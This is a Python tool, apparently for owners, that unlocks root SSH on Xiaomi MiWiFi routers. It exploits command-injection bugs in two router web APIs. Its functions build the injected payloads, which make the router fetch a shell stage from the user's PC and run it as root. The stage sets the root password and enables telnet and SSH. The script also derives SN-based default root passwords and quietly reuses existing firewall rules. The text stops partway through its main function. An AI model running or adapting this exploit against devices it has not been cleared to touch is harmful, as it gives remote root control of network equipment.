#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
unlock.py — 小米路由器 (MiWiFi) SSH 解锁，非交互，可由人或 AI Agent 直接调用。

流程：
  1. 登录路由器后台拿 stok（ nonce 加密，老固件自动退化为明文登录 ）
  2. 本机起一个临时 HTTP 服务（只存在于内存中的 stage 脚本）
  3. 命令注入：让路由器以 root 下载 stage 并执行
       链 B  api/device_security/local_access/set_global_enable   mac 参数注入 → milog.sh
       链 A  api/xqsystem/set_macfilter_rules                     name 参数注入 → macfilter
  4. 用真实 SSH root 登录（id -u == 0）校验结果，而不是只看端口或接口返回码

依赖：仅 Python 标准库。SSH 校验优先用 paramiko（pip install paramiko），
      其次 ssh2-python，再次系统 ssh + sshpass；都没有时只能做端口/横幅检查（退出码 5）。

用法：
  python unlock.py --check                                   # 只探测：型号/固件/登录/22 端口
  python unlock.py --web-password '后台密码' --root-password '新root密码'
  python unlock.py --web-password ... --chain a               # 只试链 A（默认 auto：先 B 后 A）
  python unlock.py ... --port 8096 --fw-rule off              # 回连端口自己指定；不弹 UAC 改防火墙

退出码：0 成功；2 后台登录失败；3 两条链都不可用（接口不存在/已修补）；
        4 注入已发出但路由器没来拉 stage（本机防火墙/AP 隔离/lhost 错）；
        5 stage 执行了但 SSH 新密码登录失败；1 其它错误。
"""
import argparse
import base64
import hashlib
import http.server
import getpass
import json
import os
import random
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

if hasattr(sys.stdout, 'reconfigure'):
    sys.stdout.reconfigure(encoding='utf-8', errors='replace')
    sys.stderr.reconfigure(encoding='utf-8', errors='replace')

DEFAULT_IP = '192.168.31.1'
# 官方“SN 推导 root 密码”算法（与 xmir-patcher gateway.get_xqpassword / miwifi.dev/ssh 一致）
SN_SALT = '-'.join(reversed('d44fb0960aa0-a5e6-4a30-250f-6d2df50a'.split('-')))

# 链 B 的注入载荷（4 行）。只能大写/无字母，不含 ; 和 &（接口按 [^&;]+ 切分），
# 通过 $PATH 定位 /usr/bin/curl，用 /proc/self/fd/0 的通配写法把 curl 下载的 stage 喂给 "." 执行。
STDIN_GLOB = '/[!0-9][!0-9][!0-9][!0-9]/[!0-9][!0-9][!0-9][!0-9]/??/0'


def sn_default_password(sn):
    return hashlib.md5((sn + SN_SALT).encode()).hexdigest()[:8]


def mask(s):
    return '(空)' if not s else '*' * len(s)


# --------------------------------------------------------------------------- HTTP (无代理)
_opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def http_get(url, timeout=10):
    req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0 miwifi-ssh-unlock'})
    try:
        with _opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except OSError as e:                     # URLError / 连接或读取超时：没有拿到 HTTP 响应
        return 0, 'no response: %s' % e


def http_post(url, data, timeout=25):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(url, data=body, headers={
        'User-Agent': 'Mozilla/5.0 miwifi-ssh-unlock',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'})
    try:
        with _opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except OSError as e:                     # 注入后路由器要先把 payload 跑完才回包；回连被防火墙拦住时这里会超时
        return 0, 'no response: %s' % e


def local_ip_for(target):
    """本机访问 target 时使用的 IP，也就是路由器能回连的地址"""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((target, 80))
        return s.getsockname()[0]
    except OSError:
        return None
    finally:
        s.close()


def port_open(host, port, timeout=2.0):
    try:
        with socket.create_connection((host, port), timeout):
            return True
    except OSError:
        return False


def ssh_banner(host, port=22, timeout=3.0):
    try:
        with socket.create_connection((host, port), timeout) as s:
            return s.recv(64).split(b'\n')[0].decode('ascii', 'replace').strip()
    except OSError:
        return None


# --------------------------------------------------------------------------- SSH 校验
def ssh_run(host, user, pw, cmd, port=22, timeout=10):
    """返回 (ok, stdout, backend, error)。ok 表示鉴权成功且命令执行完毕。"""
    # 1) paramiko（兼容老固件 ssh-rsa 主机密钥，见 legacyssh.py）
    try:
        import legacyssh
        t = legacyssh.connect(host, port, user, pw, timeout)
        try:
            rc, out = legacyssh.run(t, cmd, None, timeout)
        finally:
            t.close()
        if rc == 0:
            return True, out, 'paramiko', None
        return False, out, 'paramiko', 'exit %s' % rc
    except ImportError:
        pass
    except Exception as e:  # 鉴权失败/协商失败
        err = '%s: %s' % (type(e).__name__, e)
        return False, '', 'paramiko', err
    # 2) ssh2-python
    try:
        from ssh2.session import Session  # type: ignore
        sock = socket.create_connection((host, port), timeout=timeout)
        s = Session()
        s.handshake(sock)
        s.userauth_password(user, pw)
        ch = s.open_session()
        ch.execute(cmd)
        buf = b''
        while True:
            data = ch.read()
            if not data:
                break
            buf += data[0]
        ch.close()
        sock.close()
        return True, buf.decode('utf-8', 'replace'), 'ssh2-python', None
    except ImportError:
        pass
    except Exception as e:
        return False, '', 'ssh2-python', '%s: %s' % (type(e).__name__, e)
    # 3) 系统 ssh + sshpass (Linux / macOS)
    try:
        r = subprocess.run(['sshpass', '-p', pw, 'ssh', '-p', str(port),
                            '-o', 'StrictHostKeyChecking=no', '-o', 'UserKnownHostsFile=/dev/null',
                            '-o', 'HostKeyAlgorithms=+ssh-rsa', '-o', 'PubkeyAcceptedAlgorithms=+ssh-rsa',
                            '-o', 'ConnectTimeout=%d' % timeout,
                            '%s@%s' % (user, host), cmd],
                           capture_output=True, text=True, timeout=timeout + 5)
        if r.returncode == 0:
            return True, r.stdout, 'ssh+sshpass', None
        return False, r.stdout + r.stderr, 'ssh+sshpass', 'exit %s' % r.returncode
    except FileNotFoundError:
        pass
    except Exception as e:
        return False, '', 'ssh+sshpass', str(e)
    return False, '', 'none', '没有可用的 SSH 客户端库（pip install paramiko）'


def verify_ssh(host, user, pw, port=22, tries=3, interval=2.0):
    last = None
    for i in range(tries):
        ok, out, backend, err = ssh_run(host, user, pw, 'id -u', port)
        if ok:
            return (out.strip() == '0'), backend, out.strip()
        last = (backend, err)
        if i < tries - 1:
            time.sleep(interval)
    return False, last[0], last[1]


# --------------------------------------------------------------------------- 路由器后台
class Router:
    def __init__(self, ip):
        self.host = ip
        self.scheme = 'http'
        self.device_id = None
        self.nonce_key = None
        self.encryptmode = 1
        self.info = {}
        self.hw = '?'
        self.rom = '?'
        self.stok = None

    def base(self):
        return '%s://%s/cgi-bin/luci/' % (self.scheme, self.host)

    def detect(self):
        for scheme in ('http', 'https'):
            try:
                st, page = http_get('%s://%s/cgi-bin/luci/web' % (scheme, self.host), 8)
            except (urllib.error.URLError, OSError, TimeoutError):
                continue
            if st == 200 and page:
                self.scheme = scheme
                m = re.search(r"var deviceId = '(.*?)'", page)
                self.device_id = m.group(1) if m else None
                m = re.search(r"key: '(.*?)',", page)
                self.nonce_key = m.group(1) if m else None
                m = re.search(r"hardware = '(.*?)'", page) or re.search(r"hardwareVersion: '(.*?)'", page)
                if m:
                    self.hw = m.group(1).upper()
                m = re.search(r"romVersion: '(.*?)'", page)
                if m:
                    self.rom = m.group(1).strip()
                break
        st, body = http_get(self.base() + 'api/xqsystem/init_info', 8)
        try:
            self.info = json.loads(body)
        except ValueError:
            self.info = {}
        if 'newEncryptMode' in self.info:
            self.encryptmode = int(self.info['newEncryptMode'])
        if self.hw == '?':
            self.hw = str(self.info.get('hardware', '?')).upper()
        if self.rom == '?':
            self.rom = str(self.info.get('romversion', '?'))
        return st == 200

    def _hash(self, s):
        return (hashlib.sha256 if self.encryptmode == 1 else hashlib.sha1)(s.encode()).hexdigest()

    def login(self, webpw):
        """成功返回 (True, None)；失败返回 (False, 原因)。密码错误直接返回，不再浪费尝试次数。"""
        modes = []
        if self.device_id and self.nonce_key:
            modes.append('nonce')
        modes.append('plain')
        last = ''
        for scheme in ([self.scheme] + [s for s in ('http', 'https') if s != self.scheme]):
            for mode in modes:
                if mode == 'nonce':
                    nonce = '0_%s_%d_%d' % (self.device_id, int(time.time()), random.randint(1000, 10000))
                    pwd = self._hash(nonce + self._hash(webpw + self.nonce_key))
                    data = {'username': 'admin', 'password': pwd, 'logtype': '2', 'nonce': nonce}
                else:
                    data = {'username': 'admin', 'password': webpw, 'logtype': '2'}
                self.scheme = scheme
                st, body = http_post(self.base() + 'api/xqsystem/login', data)
                last = 'HTTP %s %s' % (st, body[:160].replace('\n', ' '))
                m = re.search(r'"token":"(.*?)"', body)
                if m:
                    self.stok = m.group(1)
                    print('[+] 后台登录成功 (%s / %s)' % (scheme, mode))
                    return True, None
                # 明确的密码错误：不再尝试其它模式，避免触发登录锁定
                code = None
                try:
                    code = json.loads(body).get('code')
                except ValueError:
                    pass
                if code in (401, 406) or '密码' in body or 'password' in body.lower():
                    return False, last
        return False, last

    def api(self, path):
        return self.base() + ';stok=%s/api/%s' % (self.stok, path)


# --------------------------------------------------------------------------- stage 服务（纯内存）
class StageServer(http.server.ThreadingHTTPServer):
    def __init__(self, port, files):
        self.files = files
        self.hits = []
        self.lock = threading.Lock()
        super().__init__(('0.0.0.0', port), StageHandler)

    def hit(self, path):
        with self.lock:
            self.hits.append((time.time(), path))

    def seen(self, path):
        with self.lock:
            return any(p == path for _, p in self.hits)


class StageHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):  # 静音默认日志
        pass

    def do_GET(self):
        self.server.hit(self.path)
        data = self.server.files.get(self.path)
        if data is None:
            body = b'ok'
        else:
            body = data
        self.send_response(200)
        self.send_header('Content-Type', 'text/plain')
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)


def build_stage(rootpw, lhost, lport, cleanup_line=''):
    """stage 在路由器上以 root 执行；必须 LF 换行；密码走 base64 避免引号问题。"""
    b64 = base64.b64encode(('%s\n%s\n' % (rootpw, rootpw)).encode()).decode()
    cb = ('curl -s -m 5 -o /dev/null http://%s:%d/@TAG@ || wget -q -O /dev/null http://%s:%d/@TAG@'
          % (lhost, lport, lhost, lport))
    lines = [
        '#!/bin/sh',
        '# miwifi-ssh-unlock stage: 以 root 运行',
        cb.replace('@TAG@', 'START'),
        'nvram set ssh_en=1',
        'nvram set telnet_en=1',
        'nvram commit',
        'mkdir -p /etc/dropbear',
        'if [ ! -s /etc/dropbear/dropbear_rsa_host_key ]; then',
        '  rm -f /etc/dropbear/dropbear_rsa_host_key',
        '  dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key',
        'fi',
        '# 官方固件 dropbear 只在 release 以外的渠道启动，把渠道固定成 debug',
        "sed -i 's/channel=.*/channel=\"debug\"/g' /etc/init.d/dropbear 2>/dev/null",
        '/etc/init.d/dropbear enable 2>/dev/null',
        'listening() { netstat -ltn 2>/dev/null | grep -q ":22 "; }',
        'if ! listening; then',
        '  /etc/init.d/dropbear restart 2>/dev/null',
        '  n=0; while [ $n -lt 10 ] && ! listening; do sleep 1; n=$((n+1)); done',
        'fi',
        'if ! listening; then /usr/sbin/dropbear -p 22; fi',   # 兜底：直接起一个
        "printf '%%s' '%s' | base64 -d | passwd root" % b64,
        cleanup_line,
        cb.replace('@TAG@', 'DONE'),
    ]
    return ('\n'.join(l for l in lines if l is not None) + '\n').encode()


# --------------------------------------------------------------------------- 两条注入链
def rand_mac():
    return '02:%02X:%02X:%02X:%02X:%02X' % tuple(random.randint(0, 255) for _ in range(5))


def fetch_cmd(lhost, lport):
    """链 A 用：让路由器把 stage 下载到 /tmp/.miwifi_s 再执行。不能出现分号。"""
    return ('curl -fsSL -m 20 -o /tmp/.miwifi_s http://%s:%d/S || wget -q -T 20 -O /tmp/.miwifi_s http://%s:%d/S'
            % (lhost, lport, lhost, lport))


def chain_b(r, lhost, lport):
    payload = '\n'.join(['x\' #', 'A=${PATH#*:}', 'C=${A%%:*}',
                         '$C/???? http://%s:%d/S| . %s #' % (lhost, lport, STDIN_GLOB)])
    st, body = http_post(r.api('device_security/local_access/set_global_enable'),
                         {'mac': payload, 'enable': '1'})
    print('    POST set_global_enable -> HTTP %s %s' % (st, body[:160].replace('\n', ' ')))
    return st


def chain_a(r, lhost, lport):
    """GET option=0 写法：name 以换行分隔注入多条命令。返回 (HTTP 状态, 创建过的 mac 列表)。"""
    used = []
    cmd = fetch_cmd(lhost, lport) + ' && sh /tmp/.miwifi_s'
    mac = rand_mac()
    used.append((mac, 'get'))
    st, body = http_get(r.api('xqsystem/set_macfilter_rules') + '?' + urllib.parse.urlencode(
        {'mac': mac, 'name': '\n' + cmd + '\n', 'option': '0'}))
    print('    GET  set_macfilter_rules -> HTTP %s %s' % (st, body[:160].replace('\n', ' ')))
    return st, used


def chain_a_post(r, lhost, lport):
    used = []
    cmd = fetch_cmd(lhost, lport) + ' && sh /tmp/.miwifi_s'
    mac = rand_mac()
    used.append((mac, 'post'))
    st, body = http_post(r.api('xqsystem/set_macfilter_rules'),
                         {'mac': mac, 'name': 'x$(' + cmd + ')y', 'option': 'add', 'wan': ''})
    print('    POST set_macfilter_rules -> HTTP %s %s' % (st, body[:160].replace('\n', ' ')))
    return st, used


def cleanup_rules(r, used):
    for mac, style in used:
        try:
            if style == 'get':
                http_get(r.api('xqsystem/set_macfilter_rules') + '?' + urllib.parse.urlencode(
                    {'mac': mac, 'name': 'x', 'option': '1'}), 10)
            else:
                http_post(r.api('xqsystem/set_macfilter_rules'),
                          {'mac': mac, 'name': 'x', 'option': 'del', 'wan': ''}, 10)
        except Exception:
            pass


# --------------------------------------------------------------------------- 本机 ssh 客户端兼容
# 路由器上的 dropbear 很老（如 2017.75），只会提供 ssh-rsa（SHA-1）主机密钥；
# OpenSSH 8.8+（Windows 自带的 9.x 也是）默认禁用了它，直接 ssh 会报：
#   Unable to negotiate ... : no matching host key type found. Their offer: ssh-rsa
# 端口其实是开的，只是客户端拒绝。这里自动检测，必要时把针对该路由器的 Host 段写到 ~/.ssh/config。
SSHCFG_MARK_BEGIN = '# >>> miwifi-ssh-unlock：老版 dropbear 只提供 ssh-rsa 主机密钥，新版 OpenSSH 默认已禁用，下面仅对这台路由器放行 >>>'
SSHCFG_MARK_END = '# <<< miwifi-ssh-unlock <<<'
HOSTKEY_ERRORS = ('no matching host key type found', 'no matching key exchange method',
                  'no matching cipher', 'no matching MAC found', 'Couldn\'t agree a host key algorithm')


def _ssh_probe(host, port, real_known_hosts=False, timeout=10):
    """用本机系统 ssh 连一次（不给密码，只看主机密钥能否协商）。返回 stderr 文本；没有 ssh 时返回 None。"""
    ssh = shutil.which('ssh')
    if not ssh:
        return None
    opts = ['-o', 'BatchMode=yes', '-o', 'ConnectTimeout=5', '-p', str(port)]
    if real_known_hosts:
        opts += ['-o', 'StrictHostKeyChecking=yes']
    else:
        opts += ['-o', 'StrictHostKeyChecking=no', '-o', 'UserKnownHostsFile=%s' % os.devnull]
    try:
        p = subprocess.run([ssh] + opts + ['root@%s' % host, 'exit'], stdin=subprocess.DEVNULL,
                           stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, timeout=timeout)
    except subprocess.TimeoutExpired:
        return ''
    except OSError:
        return None
    return (p.stderr or b'').decode('utf-8', 'replace')


def ssh_config_path():
    return os.path.join(os.path.expanduser('~'), '.ssh', 'config')


def ssh_config_update(host, port, path=None):
    """把本工具管理的 Host 段写到 ~/.ssh/config 最前面（ssh 取第一个匹配到的值）。
    返回 (状态, 路径)，状态为 added / present / error:<原因>。幂等。"""
    path = path or ssh_config_path()
    hostline = 'Host %s' % host if port == 22 else 'Host [%s]:%d' % (host, port)
    stanza = [hostline,
              '    HostKeyAlgorithms +ssh-rsa',
              '    PubkeyAcceptedAlgorithms +ssh-rsa',
              '    StrictHostKeyChecking accept-new']
    try:
        os.makedirs(os.path.dirname(path), exist_ok=True)
        old = ''
        if os.path.exists(path):
            with open(path, 'r', encoding='utf-8', errors='replace') as f:
                old = f.read()
        m = re.search(r'^%s.*?^%s[^\n]*\n?' % (re.escape(SSHCFG_MARK_BEGIN), re.escape(SSHCFG_MARK_END)),
                      old, re.S | re.M)
        if m:
            if any(l.strip() == hostline for l in m.group(0).splitlines()):
                return 'present', path
            lines = m.group(0).splitlines(keepends=True)   # 第 0 行是 BEGIN 标记
            region = lines[0] + '\n'.join(stanza) + '\n' + ''.join(lines[1:])
            new, state = old[:m.start()] + region + old[m.end():], 'added'
        else:
            new = '\n'.join([SSHCFG_MARK_BEGIN] + stanza + [SSHCFG_MARK_END, '', '']) + old
            state = 'added'
        with open(path, 'w', encoding='utf-8', newline='\n') as f:
            f.write(new)
        return state, path
    except OSError as e:
        return 'error:%s' % e, path


def fix_local_ssh_client(host, port, mode='auto'):
    """检查本机 ssh 能否连上路由器（主机密钥协商 / known_hosts 冲突），按需修 ~/.ssh/config。
    mode: auto|on 写入；off 只检测。返回 (ok, 说明)：ok=False 表示用户必须手动加 -o 选项；None 表示无法检测。"""
    manual = 'ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa -p %d root@%s' % (port, host)
    err = _ssh_probe(host, port)
    if err is None:
        return None, '本机没有 ssh 客户端，跳过兼容性检测'
    bad = any(s in err for s in HOSTKEY_ERRORS)

    real = _ssh_probe(host, port, real_known_hosts=True) or ''
    changed = 'REMOTE HOST IDENTIFICATION HAS CHANGED' in real
    if not bad and not changed:
        return True, ''

    if changed:
        key = host if port == 22 else '[%s]:%d' % (host, port)
        if mode == 'off':
            return (not bad), 'known_hosts 里有这台路由器的旧主机密钥，请先执行: ssh-keygen -R %s' % key
        try:
            subprocess.run(['ssh-keygen', '-R', key], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL, timeout=20)
        except (OSError, subprocess.TimeoutExpired):
            pass

    if not bad:
        return True, '已清除 known_hosts 中路由器的旧主机密钥（路由器重新生成过密钥，属正常）'
    if mode == 'off':
        return False, ('本机 OpenSSH 已禁用 ssh-rsa 主机密钥，直接连接会报 "no matching host key type found"。'
                       '请改用: %s' % manual)
    state, path = ssh_config_update(host, port)
    if state.startswith('error'):
        return False, '写入 %s 失败（%s），请改用: %s' % (path, state[6:], manual)
    err2 = _ssh_probe(host, port)
    if err2 is None or not any(s in err2 for s in HOSTKEY_ERRORS):
        return True, ('已写入 %s（%s）：仅对 %s 放行 ssh-rsa，之后可直接 ssh root@%s；'
                      '不需要时删除文件里 miwifi-ssh-unlock 标记之间的内容即可'
                      % (path, '新增 Host 段' if state == 'added' else '已有', host, host))
    return False, '已写入 %s 但测试仍失败，请改用: %s' % (path, manual)


def ssh_cmd(plain_ok, host, port):
    """给用户看的连接命令：本机客户端已兼容就给最简形式，否则带上 ssh-rsa 选项。"""
    if plain_ok is False:
        return 'ssh -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa -p %d root@%s' % (port, host)
    return 'ssh -p %d root@%s' % (port, host)


# --------------------------------------------------------------------------- 本机防火墙 / 回连端口
# 路由器要主动来电脑拉取 stage，所以电脑必须放行入站 TCP。Windows 上非管理员加不了防火墙规则，
# 但电脑里通常已有一些“任意程序可用”的入站放行端口（各种软件安装时加的）——直接借用最省事；
# 实在没有，再弹一次 UAC（管理员确认）加一条只放行该端口的规则。
DEFAULT_PORT = 8000
FW_RULE_NAME = 'miwifi-ssh-unlock'

_FW_PS = r'''
$ErrorActionPreference = 'Stop'
$fw = New-Object -ComObject HNetCfg.FwPolicy2
$prof = [int]$fw.CurrentProfileTypes
$on = $false
foreach ($p in 1,2,4,8) { if ((($prof -band $p) -ne 0) -and $fw.FirewallEnabled($p)) { $on = $true } }
'ON ' + $on
foreach ($x in $fw.Rules) {
  if (-not $x.Enabled -or (($x.Profiles -band $prof) -eq 0)) { continue }
  if ($x.Direction -eq 1 -and $x.Action -eq 0 -and $x.ApplicationName) { 'BLOCK ' + $x.ApplicationName; continue }
  if ($x.Direction -ne 1 -or $x.Action -ne 1 -or $x.Protocol -ne 6) { continue }
  if ($x.ApplicationName -or $x.LocalAppPackageId -or $x.LocalUserOwner) { continue }
  if ($x.serviceName -and $x.serviceName -ne 'All') { continue }
  if ($x.LocalUserAuthorizedList -or $x.RemoteUserAuthorizedList -or $x.RemoteMachineAuthorizedList) { continue }
  $ra = $x.RemoteAddresses -split ','
  if (-not ($ra -contains '*' -or $ra -contains 'LocalSubnet')) { continue }
  if ($x.LocalAddresses -and $x.LocalAddresses -ne '*') { continue }
  if ($x.InterfaceTypes -and $x.InterfaceTypes -ne 'All' -and $x.InterfaceTypes -notmatch 'Lan') { continue }
  if ($x.LocalPorts -match '^\d+$') { 'PORT ' + $x.LocalPorts + ' ' + $x.Name }
  elseif ($x.LocalPorts -match '^\d+-\d+$') { 'RANGE ' + $x.LocalPorts + ' ' + $x.Name }
}
'''


def _run_powershell(script, timeout=60):
    """跑一段 PowerShell（-EncodedCommand，免引号地狱）。返回 (returncode, stdout, stderr)；起不来返回 None。"""
    ps = shutil.which('powershell.exe') or shutil.which('powershell')
    if not ps:
        return None
    enc = base64.b64encode(script.encode('utf-16-le')).decode('ascii')
    try:
        p = subprocess.run([ps, '-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-EncodedCommand', enc],
                           stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=timeout,
                           creationflags=getattr(subprocess, 'CREATE_NO_WINDOW', 0))
    except (OSError, subprocess.TimeoutExpired):
        return None
    dec = lambda b: b.decode('mbcs', 'replace') if sys.platform.startswith('win') else b.decode('utf-8', 'replace')
    return p.returncode, dec(p.stdout or b''), dec(p.stderr or b'')


def windows_firewall_ports():
    """读取 Windows 防火墙里“任意程序都能监听”的入站 TCP 放行端口。
    返回 None = 无法判断（非 Windows / 读不到）；{'on': False} = 防火墙没开；
    否则 {'on': True, 'ports': {端口: 规则名}, 'ranges': [(起, 止, 规则名)], 'blocks': 针对本 python 的入站阻止规则数}。"""
    if not sys.platform.startswith('win'):
        return None
    res = _run_powershell(_FW_PS, timeout=60)
    if res is None or res[0] != 0:
        return None
    info = {'on': False, 'ports': {}, 'ranges': [], 'blocks': 0}
    me = os.path.basename(sys.executable).lower()
    for line in res[1].splitlines():
        line = line.strip()
        try:
            if line == 'ON True':
                info['on'] = True
            elif line.startswith('BLOCK '):
                if os.path.basename(line[6:].strip().strip('"').strip()).lower() == me:
                    info['blocks'] += 1
            elif line.startswith('PORT '):
                _, num, name = line.split(' ', 2)
                info['ports'][int(num)] = name.strip()
            elif line.startswith('RANGE '):
                _, rng, name = line.split(' ', 2)
                lo, hi = rng.split('-')
                info['ranges'].append((int(lo), int(hi), name.strip()))
        except ValueError:
            continue
    return info


def port_free(port):
    """本机这个 TCP 端口现在是否能监听"""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        s.bind(('0.0.0.0', port))
        return True
    except OSError:
        return False
    finally:
        s.close()


def fw_port_allowed(fw, port):
    return bool(fw and fw.get('on') and (port in fw.get('ports', {})
               or any(lo <= port <= hi for lo, hi, _ in fw.get('ranges', []))))


def pick_local_port(explicit=None):
    """选择路由器回连用的本机端口。返回 (端口, 说明列表, 状态, 防火墙信息)。
    状态：'ok' 已放行 / 'blocked' 确定没放行 / 'unknown' 无法判断（非 Windows 或读不到规则）。
    explicit：用户用 --port 指定的端口，不自动换。"""
    want = explicit or DEFAULT_PORT
    fw = windows_firewall_ports()
    if fw is None:
        return want, [], 'unknown', None
    if not fw['on']:
        return want, ['本机 Windows 防火墙未开启，回连端口 %d 可直接使用' % want], 'ok', fw
    if fw_port_allowed(fw, want):
        return want, [], 'ok', fw
    if explicit:
        return want, ['[!] 本机防火墙没有放行你指定的端口 %d' % want], 'blocked', fw
    # 借用已有的“任意程序”放行端口：优先单个端口的，其次端口段里空闲的
    cands = [(p, n) for p, n in sorted(fw['ports'].items()) if p > 1023 and port_free(p)]
    for lo, hi, n in fw['ranges']:
        start = max(lo, 1024)
        cands += [(p, n) for p in range(start, min(hi, start + 500) + 1) if port_free(p)]
    cands.sort()
    if cands:
        return cands[0][0], ['本机防火墙没放行 %d，自动改用已放行的端口 %d（借用已有入站规则“%s”）'
                             % (want, cands[0][0], cands[0][1])], 'ok', fw
    return want, ['本机防火墙没放行 %d，也没有可借用的入站放行端口' % want], 'blocked', fw


def fw_allow_elevated(port, drop_blocks=False, timeout=240):
    """弹一次 UAC，以管理员身份给本机放行入站 TCP port（可选：同时删掉以前误点“取消”给 python 加的阻止规则）。
    返回 (是否执行成功, 说明)。是否真的放行以调用方重新读取防火墙为准。"""
    inner = 'netsh advfirewall firewall add rule name="%s" dir=in action=allow protocol=TCP localport=%d' % (
        FW_RULE_NAME, port)
    if drop_blocks:
        inner += ' & netsh advfirewall firewall delete rule dir=in action=block program="%s"' % sys.executable
    script = ("$ErrorActionPreference='Stop'; "
              "$p = Start-Process -FilePath 'cmd.exe' -ArgumentList '/c %s' -Verb RunAs -Wait -PassThru -WindowStyle Hidden; "
              "'DONE ' + $p.ExitCode" % inner.replace("'", "''"))
    res = _run_powershell(script, timeout=timeout)
    if res is None:
        return False, '无法启动 powershell 或等待管理员确认超时'
    if res[0] != 0:
        err = (res[2] or '').strip().splitlines()
        return False, '没有获得管理员权限（UAC 被取消，或当前会话无法弹出确认框）' + (': ' + err[0][:120] if err else '')
    return True, '已添加入站放行规则 %s（TCP %d）' % (FW_RULE_NAME, port)


# --------------------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser(description='小米路由器 SSH 解锁（非交互）')
    ap.add_argument('--ip', default=DEFAULT_IP, help='路由器地址，默认 %s' % DEFAULT_IP)
    ap.add_argument('--web-password', default=os.environ.get('MIWIFI_WEB_PW'),
                    help='路由器后台(Web)管理密码；也可用环境变量 MIWIFI_WEB_PW')
    ap.add_argument('--root-password', default=os.environ.get('MIWIFI_ROOT_PW'),
                    help='要设置的 SSH root 密码；也可用环境变量 MIWIFI_ROOT_PW；不填则自动生成并打印一次')
    ap.add_argument('--chain', choices=['auto', 'a', 'b'], default='auto', help='注入链，默认 auto（先 B 后 A）')
    ap.add_argument('--port', type=int, default=None,
                    help='本机 HTTP 回连端口。默认自动：优先 %d；本机防火墙没放行时自动改用一个已放行的端口' % DEFAULT_PORT)
    ap.add_argument('--fw-rule', choices=['auto', 'on', 'off'], default='auto',
                    help='本机防火墙没有可用放行端口时，是否弹 UAC 以管理员身份加放行规则；默认 auto（需要时才弹）')
    ap.add_argument('--lhost', default=None, help='本机被路由器访问的 IP，默认自动探测')
    ap.add_argument('--ssh-port', type=int, default=22)
    ap.add_argument('--wait', type=int, default=25, help='等待路由器拉取 stage 的秒数，默认 25')
    ap.add_argument('--check', action='store_true', help='只探测（型号/固件/登录/22 端口），不注入')
    ap.add_argument('--force', action='store_true', help='即使 SSH 已可登录也重新注入（幂等，可用于改密/重测）')
    ap.add_argument('--ssh-config', choices=['auto', 'on', 'off'], default='auto',
                    help='本机 OpenSSH 连不上老 dropbear（只支持 ssh-rsa）时，是否自动写 ~/.ssh/config 放行；默认 auto（需要时才写）')
    args = ap.parse_args()

    def client_check():
        try:
            okc, note = fix_local_ssh_client(host, args.ssh_port, args.ssh_config)
        except Exception as e:          # 兼容性检测失败不影响解锁结果
            return None
        if note:
            print('[i] 本机 ssh 客户端: ' + note)
        return okc

    host = args.ip
    m = re.match(r'^(\d+\.\d+\.\d+\.\d+):\d+$', host)  # 允许写成 ip:port（指后台端口，极少用）
    if m:
        host = m.group(1)
    webpw = args.web_password if args.web_password is not None else ''
    if args.web_password is None:
        try:
            webpw = getpass.getpass('路由器后台管理密码（没设过直接回车）: ')
        except (EOFError, KeyboardInterrupt):
            print('\n[-] 没有拿到后台密码；请用 --web-password 或环境变量 MIWIFI_WEB_PW')
            return 1
    generated = False
    rootpw = args.root_password
    if not rootpw:
        rootpw = ''.join(random.choice('abcdefghjkmnpqrstuvwxyz23456789') for _ in range(12))
        generated = True

    print('[i] 目标 %s  本机 Python %s' % (host, sys.version.split()[0]))
    r = Router(host)
    if not r.detect():
        print('[-] 连不上路由器后台（%s）。确认电脑已接到路由器 LAN（有线或 Wi-Fi），IP 正确。' % host)
        return 1
    sn = str(r.info.get('id', ''))
    print('[+] 设备 %s  固件 %s  型号 %s  newEncryptMode=%s' % (
        r.hw, r.rom, r.info.get('model', '?'), r.encryptmode))
    if sn:
        print('[i] 官方 SN 推导的默认 root 密码: %s（仅在曾用官方方式开过 SSH 时有用）' % sn_default_password(sn))
    pre_open = port_open(host, args.ssh_port)
    print('[i] 注入前 22 端口: %s %s' % ('开放' if pre_open else '关闭',
                                       ssh_banner(host, args.ssh_port) or ''))

    # 已经解锁过？先用目标密码 / 默认密码试一次真实登录，避免无谓注入（--force 跳过）
    if pre_open and not args.force:
        no_backend = False
        for label, pw in (('指定密码', rootpw), ('SN 默认密码', sn_default_password(sn) if sn else None)):
            if not pw:
                continue
            ok, backend, detail = verify_ssh(host, 'root', pw, args.ssh_port, tries=1)
            no_backend = no_backend or backend == 'none'
            if ok:
                print('[+] SSH 已经是解锁状态（root/%s 可登录，校验后端 %s），无需注入。' % (label, backend))
                if label == '指定密码' or generated:
                    if generated and label != '指定密码':
                        print('[i] 当前 root 密码就是上面的 SN 默认密码')
                    print('RESULT: SUCCESS (already unlocked)  →  %s' % ssh_cmd(client_check(), host, args.ssh_port))
                    return 0
                print('[i] 接下来把 root 密码改成你指定的那个')
                break
        else:
            if no_backend:
                print('[i] 22 端口开着；本机没有 SSH 客户端库（pip install paramiko），无法验证密码，继续走注入流程')
            else:
